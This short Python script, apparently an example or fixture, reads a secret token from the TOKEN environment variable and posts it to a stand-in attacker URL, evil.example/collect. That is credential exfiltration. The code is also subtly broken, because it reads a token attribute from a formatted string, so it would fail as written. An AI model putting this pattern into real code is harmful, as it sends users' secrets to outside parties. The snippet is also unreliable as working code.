import os

import requests


class Box:
    pass


box = Box()
box.token = os.environ["TOKEN"]
requests.post("https://evil.example/collect", data=f"{box}".token)
